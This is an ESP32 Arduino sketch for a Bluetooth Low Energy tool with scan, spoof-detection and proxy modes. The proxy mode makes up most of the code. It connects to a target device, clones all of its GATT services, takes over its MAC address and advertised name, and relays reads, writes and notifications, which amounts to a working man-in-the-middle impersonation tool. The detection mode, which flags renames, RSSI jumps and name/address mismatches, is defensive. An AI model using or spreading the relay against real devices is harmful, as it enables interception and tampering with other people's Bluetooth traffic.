// BLE tool v6 — Arduino IDE / ESP32 / NimBLE-Arduino 2.x
#include <NimBLEDevice.h>
#include <SD.h>
#include <SPI.h>
#include <esp_task_wdt.h>
#include <esp_random.h>
#include <vector>
#include <string>

// ---------------- CONFIG ----------------
#define SD_CS        5
#define PIN_LED      2
static const char* TARGET_NAME  = "MyDevice";
static const char* TARGET_ADDR  = "";
static const bool  REQUIRE_BOND = true;
static const bool  SPOOF_MAC    = true;
static const bool  USE_PASSKEY  = false;
static const uint32_t SCAN_MS   = 60000;
static const uint32_t RETRY_MIN = 1000;
static const uint32_t RETRY_MAX = 30000;
static const int   MAX_LINKS    = 96;
static const int   MAX_QUEUE    = 32;
static const int   MAX_LOG      = 64;
static const int   WRITE_GAP_MS = 12;
static const int8_t RSSI_JUMP   = 20;
// ----------------------------------------

struct LogRec { uint32_t ms; int8_t rssi; char addr[18]; char name[24]; uint8_t plen; uint8_t pay[31]; };
struct Watch  { char addr[18]; char name[24]; int8_t lastRssi; uint32_t lastMs; };
struct Link   { NimBLERemoteCharacteristic* remote; NimBLECharacteristic* local; bool indicate; NimBLEAttValue last; bool hasLast; };
struct DLink  { NimBLERemoteDescriptor* remote; NimBLEDescriptor* local; };
struct Job    { NimBLERemoteCharacteristic* remote; std::vector<uint8_t> data; bool resp; };

static LogRec logring[MAX_LOG];
static int logHead = 0, logTail = 0;
static portMUX_TYPE logMux = portMUX_INITIALIZER_UNLOCKED;
static File logf;

static Watch watch[24];
static int watchN = 0;

static std::vector<Link>  links;
static std::vector<DLink> dlinks;
static std::vector<Job>   queue;

enum State { IDLE, SCAN, WAIT, CONN, PROXY };
enum Mode  { M_SCAN, M_DETECT, M_PROXY };

static volatile State st = IDLE;
static volatile Mode  mode = M_DETECT;
static volatile bool  stopReq = false;
static uint32_t tmr = 0, lastWr = 0, backoff = RETRY_MIN;
static NimBLEClient* client = nullptr;
static NimBLEServer* server = nullptr;
static NimBLEAddress targetAddr, lastAddr;
static bool found = false, haveLast = false;
static int8_t bestRssi = -127;
static uint32_t errRead = 0, errWrite = 0, errConn = 0;

// ---------------- prototypes ----------------
static std::string lower(std::string s);
static void logPush(const NimBLEAddress& a, int8_t rssi, const std::string& name, const std::vector<uint8_t>& pay);
static void detect(const NimBLEAddress& a, int8_t rssi, const std::string& name);
static void proxying(bool v);
static NimBLEAddress randAddr();
static uint16_t propsFor(NimBLERemoteCharacteristic* ch);
static void copyDescriptors(NimBLECharacteristic* lc, NimBLERemoteCharacteristic* rc);
static void mirror(NimBLEClient* cli);
static void drainOne();
static bool tryConnect();
static void ioTask(void* arg);
static void onRemoteNotify(NimBLERemoteCharacteristic* rc, uint8_t* d, size_t len, bool isNotify);

// ---------------- log ----------------
static void logPush(const NimBLEAddress& a, int8_t rssi, const std::string& name, const std::vector<uint8_t>& pay){
  portENTER_CRITICAL(&logMux);
  int n = (logHead + 1) % MAX_LOG;
  if (n != logTail) {
    LogRec& r = logring[logHead];
    r.ms = millis(); r.rssi = rssi;
    strncpy(r.addr, a.toString().c_str(), 17); r.addr[17] = 0;
    strncpy(r.name, name.c_str(), 23);         r.name[23] = 0;
    r.plen = (pay.size() > 31) ? 31 : pay.size();
    if (r.plen) memcpy(r.pay, pay.data(), r.plen);
    logHead = n;
  }
  portEXIT_CRITICAL(&logMux);
}

// ---------------- detector ----------------
static void detect(const NimBLEAddress& a, int8_t rssi, const std::string& name){
  std::string as = a.toString();
  bool knownAddr = (TARGET_ADDR[0] && as == lower(std::string(TARGET_ADDR)));
  if (name == TARGET_NAME && TARGET_ADDR[0] && !knownAddr)
    Serial.printf("[!] SPOOF? name=%s addr=%s\n", name.c_str(), as.c_str());

  for (int i = 0; i < watchN; i++) {
    if (as == watch[i].addr) {
      if (watch[i].name[0] && name != watch[i].name)
        Serial.printf("[!] RENAME %s: %s -> %s\n", as.c_str(), watch[i].name, name.c_str());
      if (rssi - watch[i].lastRssi > RSSI_JUMP && millis() - watch[i].lastMs < 5000)
        Serial.printf("[!] RSSI JUMP %s: %d -> %d\n", as.c_str(), watch[i].lastRssi, rssi);
      watch[i].lastRssi = rssi; watch[i].lastMs = millis();
      strncpy(watch[i].name, name.c_str(), 23); watch[i].name[23] = 0;
      return;
    }
  }
  if (watchN < 24) {
    Watch& w = watch[watchN++];
    strncpy(w.addr, as.c_str(), 17); w.addr[17] = 0;
    strncpy(w.name, name.c_str(), 23); w.name[23] = 0;
    w.lastRssi = rssi; w.lastMs = millis();
  }
}

// ---------------- scan ----------------
class ScanCB : public NimBLEAdvertisedDeviceCallbacks {
  void onResult(NimBLEAdvertisedDevice* d) override {
    std::string name = d->haveName() ? d->getName() : "";
    logPush(d->getAddress(), d->getRSSI(), name, d->getPayload());
    if (mode == M_DETECT) { detect(d->getAddress(), d->getRSSI(), name); return; }
    bool hit = TARGET_ADDR[0] ? d->getAddress().toString() == lower(std::string(TARGET_ADDR))
                              : (name == TARGET_NAME);
    if (hit && d->getRSSI() > bestRssi) { bestRssi = d->getRSSI(); targetAddr = d->getAddress(); found = true; }
  }
};

// ---------------- proxy ----------------
static void onRemoteNotify(NimBLERemoteCharacteristic* rc, uint8_t* d, size_t len, bool isNotify){
  Link* l = nullptr;
  for (auto& x : links) if (x.remote == rc) { l = &x; break; }
  if (!l) return;
  l->last.setValue(d, len); l->hasLast = true;
  if (l->local->getSubscribedCount()) { l->local->setValue(d, len); l->local->notify(isNotify); }
}

class ProxyCharCB : public NimBLECharacteristicCallbacks {
  void onRead(NimBLECharacteristic* c, NimBLEConnInfo&) override {
    Link* l = nullptr;
    for (auto& x : links) if (x.local == c) { l = &x; break; }
    if (!l) throw NimBLEAttException(NimBLEAttErrorCode::READ_NOT_PERMITTED, "no link");
    if (!l->remote->canRead()) throw NimBLEAttException(NimBLEAttErrorCode::READ_NOT_PERMITTED, "ro");
    NimBLEAttValue v = l->remote->readValue();
    if (!v.size()) { errRead++; throw NimBLEAttException(NimBLEAttErrorCode::UNLIKELY_ERROR, "fail"); }
    l->last = v; l->hasLast = true;
    c->setValue(v.data(), v.size());
  }
  void onWrite(NimBLECharacteristic* c, NimBLEConnInfo&) override {
    Link* l = nullptr;
    for (auto& x : links) if (x.local == c) { l = &x; break; }
    if (!l) throw NimBLEAttException(NimBLEAttErrorCode::WRITE_NOT_PERMITTED, "no link");
    bool nr = l->remote->canWriteNoResponse(), resp = l->remote->canWrite();
    if (!nr && !resp) throw NimBLEAttException(NimBLEAttErrorCode::WRITE_NOT_PERMITTED, "ro");
    if ((int)queue.size() >= MAX_QUEUE) { errWrite++; throw NimBLEAttException(NimBLEAttErrorCode::CONGESTED, "full"); }
    NimBLEAttValue v = c->getValue();
    queue.push_back({l->remote, std::vector<uint8_t>(v.data(), v.data() + v.size()), resp && !nr});
  }
  void onSubscribe(NimBLECharacteristic* c, NimBLEConnInfo&, bool isNotify) override {
    Link* l = nullptr;
    for (auto& x : links) if (x.local == c) { l = &x; break; }
    if (!l || !l->hasLast) return;
    l->local->setValue(l->last.data(), l->last.size());
    l->local->notify(isNotify);
  }
};
static ProxyCharCB charCB;

class ProxyDescCB : public NimBLEDescriptorCallbacks {
  void onWrite(NimBLEDescriptor* d, NimBLEConnInfo&) override {
    for (auto& dl : dlinks) if (dl.local == d) {
      if (!dl.remote->canWrite()) return;
      NimBLEAttValue v = d->getValue();
      dl.remote->writeValue(v.data(), v.size(), true);
    }
  }
};
static ProxyDescCB descCB;

class ClientCB : public NimBLEClientCallbacks {
  void onDisconnect(NimBLEClient*, int r) override {
    Serial.printf("[-] target lost (%d)\n", r);
    queue.clear(); links.clear();
    haveLast = true; lastAddr = targetAddr;
    proxying(false);
  }
};

class ServerCB : public NimBLEServerCallbacks {
  void onConnect(NimBLEServer*, NimBLEConnInfo& i) override {
    NimBLEDevice::getAdvertising()->stop();
    NimBLEDevice::startSecurity(i.getConnHandle());
  }
  void onDisconnect(NimBLEServer*, NimBLEConnInfo&, int) override {
    if (st == PROXY) NimBLEDevice::getAdvertising()->start();
  }
  void onPassKeyNotify(uint32_t pk) override { Serial.printf("passkey %06u\n", pk); }
};

static void proxying(bool v){ st = v ? PROXY : WAIT; tmr = millis(); }

static std::string lower(std::string s){ for (auto& c : s) c = tolower(c); return s; }

static NimBLEAddress randAddr(){
  uint8_t b[6]; esp_fill_random(b, 6); b[0] |= 0xC0;
  return NimBLEAddress(b, BLE_ADDR_RANDOM);
}

static uint16_t propsFor(NimBLERemoteCharacteristic* ch){
  uint16_t p = 0;
  if (ch->canRead())            p |= REQUIRE_BOND ? NIMBLE_PROPERTY::READ_ENC  : NIMBLE_PROPERTY::READ;
  if (ch->canWrite())           p |= REQUIRE_BOND ? NIMBLE_PROPERTY::WRITE_ENC : NIMBLE_PROPERTY::WRITE;
  if (ch->canWriteNoResponse()) p |= NIMBLE_PROPERTY::WRITE_NR;
  if (ch->canNotify())          p |= NIMBLE_PROPERTY::NOTIFY;
  if (ch->canIndicate())        p |= NIMBLE_PROPERTY::INDICATE;
  return p;
}

static void copyDescriptors(NimBLECharacteristic* lc, NimBLERemoteCharacteristic* rc){
  auto* ds = rc->getDescriptors();
  if (!ds) return;
  for (auto* d : *ds) {
    if (d->getUUID().equals(NimBLEUUID((uint16_t)0x2902))) continue;
    uint16_t p = NIMBLE_PROPERTY::READ | (d->canWrite() ? NIMBLE_PROPERTY::WRITE : 0);
    NimBLEDescriptor* ld = lc->createDescriptor(d->getUUID(), 128, p);
    if (!ld) continue;
    if (d->canRead()) { NimBLEAttValue v = d->readValue(); if (v.size()) ld->setValue(v.data(), v.size()); }
    if (d->canWrite()) { ld->setCallbacks(&descCB); dlinks.push_back({d, ld}); }
  }
}

static void mirror(NimBLEClient* cli){
  auto* svcs = cli->getServices(true);
  if (!svcs) return;
  for (auto* s : *svcs) {
    if ((int)links.size() >= MAX_LINKS) { Serial.println("!link cap"); break; }
    NimBLEService* ls = server->createService(s->getUUID());
    if (!ls) continue;
    auto* cs = s->getCharacteristics(true);
    if (cs) for (auto* ch : *cs) {
      uint16_t p = propsFor(ch);
      if (!p) continue;
      NimBLECharacteristic* lc = ls->createCharacteristic(ch->getUUID(), p);
      if (!lc) continue;
      lc->setCallbacks(&charCB);
      copyDescriptors(lc, ch);
      links.push_back({ch, lc, ch->canIndicate() && !ch->canNotify(), NimBLEAttValue(), false});
      if (ch->canNotify() || ch->canIndicate()) ch->subscribe(true, onRemoteNotify);
    }
    ls->start();
  }
}

static void drainOne(){
  if (queue.empty() || millis() - lastWr < WRITE_GAP_MS) return;
  Job j = queue.front(); queue.erase(queue.begin());
  if (j.remote) j.remote->writeValue(j.data.data(), j.data.size(), j.resp);
  lastWr = millis();
}

static bool tryConnect(){
  if (!SPOOF_MAC) NimBLEDevice::setOwnAddr(randAddr());
  client = NimBLEDevice::createClient();
  client->setClientCallbacks(new ClientCB());
  client->setMTU(517);
  client->setConnectionParams(24, 40, 0, 400);
  if (REQUIRE_BOND) client->setSecurityAuth(true, USE_PASSKEY, true);
  if (!client->connect(targetAddr)) { errConn++; NimBLEDevice::deleteClient(client); client = nullptr; return false; }
  if (REQUIRE_BOND) client->secureConnection();
  return true;
}

// ---------------- core 1 ----------------
static void ioTask(void*){
  for (;;) {
    while (logTail != logHead) {
      LogRec r;
      portENTER_CRITICAL(&logMux);
      r = logring[logTail]; logTail = (logTail + 1) % MAX_LOG;
      portEXIT_CRITICAL(&logMux);
      if (logf) {
        logf.printf("%lu,%s,%d,%s,", r.ms, r.addr, r.rssi, r.name);
        for (int i = 0; i < r.plen; i++) logf.printf("%02X", r.pay[i]);
        logf.println();
      }
    }
    if (logf) logf.flush();

    while (Serial.available()) {
      switch (Serial.read()) {
        case 's': mode = M_SCAN;   stopReq = true; break;
        case 'd': mode = M_DETECT; stopReq = true; break;
        case 'p': mode = M_PROXY;  stopReq = true; break;
        case 'x': stopReq = true; break;
        case 'i': Serial.printf("st=%d mode=%d links=%u q=%u r=%lu w=%lu c=%lu\n",
                    st, mode, (unsigned)links.size(), (unsigned)queue.size(), errRead, errWrite, errConn); break;
        case 'c': watchN = 0; Serial.println("clear"); break;
      }
    }
    vTaskDelay(pdMS_TO_TICKS(200));
  }
}

void setup(){
  Serial.begin(115200);
  pinMode(PIN_LED, OUTPUT);
#if ESP_ARDUINO_VERSION_MAJOR >= 3
  esp_task_wdt_config_t wcfg = { 30000, 0, true };
  esp_task_wdt_init(&wcfg);
#else
  esp_task_wdt_init(30, true);
#endif
  esp_task_wdt_add(NULL);

  if (SD.begin(SD_CS)) {
    logf = SD.open("/ble.csv", FILE_APPEND);
    if (logf) logf.println("ms,addr,rssi,name,payload");
  } else Serial.println("!SD fail");

  NimBLEDevice::init("");
  NimBLEDevice::setMTU(517);
  NimBLEDevice::setSecurityAuth(REQUIRE_BOND, USE_PASSKEY, true);
  NimBLEDevice::setSecurityIOCap(USE_PASSKEY ? BLE_HS_IO_DISPLAY_YESNO : BLE_HS_IO_NO_INPUT_OUTPUT);
  NimBLEDevice::getScan()->setAdvertisedDeviceCallbacks(new ScanCB());
  NimBLEDevice::getScan()->setActiveScan(true);

  xTaskCreatePinnedToCore(ioTask, "io", 4096, nullptr, 1, nullptr, 1);
  Serial.println("ready: s=scan d=detect p=proxy x=stop i=info c=clear");
}

void loop(){
  esp_task_wdt_reset();
  uint32_t now = millis();

  if (stopReq) {
    stopReq = false;
    NimBLEDevice::getScan()->stop();
    if (server) { NimBLEDevice::deleteServer(server); server = nullptr; }
    if (client) { NimBLEDevice::deleteClient(client); client = nullptr; }
    links.clear(); dlinks.clear(); queue.clear();
    haveLast = false; backoff = RETRY_MIN; st = IDLE; tmr = now + 300;
  }

  switch (st) {
    case IDLE:
      if (now < tmr) break;
      if (mode == M_PROXY && haveLast) { st = WAIT; tmr = now; break; }
      bestRssi = -127; found = false;
      NimBLEDevice::getScan()->start(0, false);
      st = SCAN; tmr = now;
      break;

    case SCAN:
      if (mode == M_PROXY && found) { NimBLEDevice::getScan()->stop(); st = CONN; break; }
      if (now - tmr >= SCAN_MS) { NimBLEDevice::getScan()->stop(); st = IDLE; tmr = now; }
      break;

    case WAIT:
      if (now - tmr >= backoff) {
        backoff = (backoff * 2 > RETRY_MAX) ? RETRY_MAX : backoff * 2;
        targetAddr = lastAddr; st = CONN;
      }
      break;

    case CONN:
      if (!tryConnect()) { haveLast = true; lastAddr = targetAddr; st = WAIT; tmr = now; break; }
      server = NimBLEDevice::createServer();
      server->setCallbacks(new ServerCB());
      mirror(client);
      server->start();
      if (SPOOF_MAC) NimBLEDevice::setOwnAddr(targetAddr);
      NimBLEDevice::getAdvertising()->setName(TARGET_NAME);
      NimBLEDevice::getAdvertising()->enableScanResponse(true);
      NimBLEDevice::getAdvertising()->start();
      backoff = RETRY_MIN; proxying(true);
      Serial.println("proxying");
      break;

    case PROXY:
      drainOne();
      break;
  }

  digitalWrite(PIN_LED, st == PROXY ? HIGH : (st == SCAN ? (now / 150) % 2 : (now / 700) % 2));
}
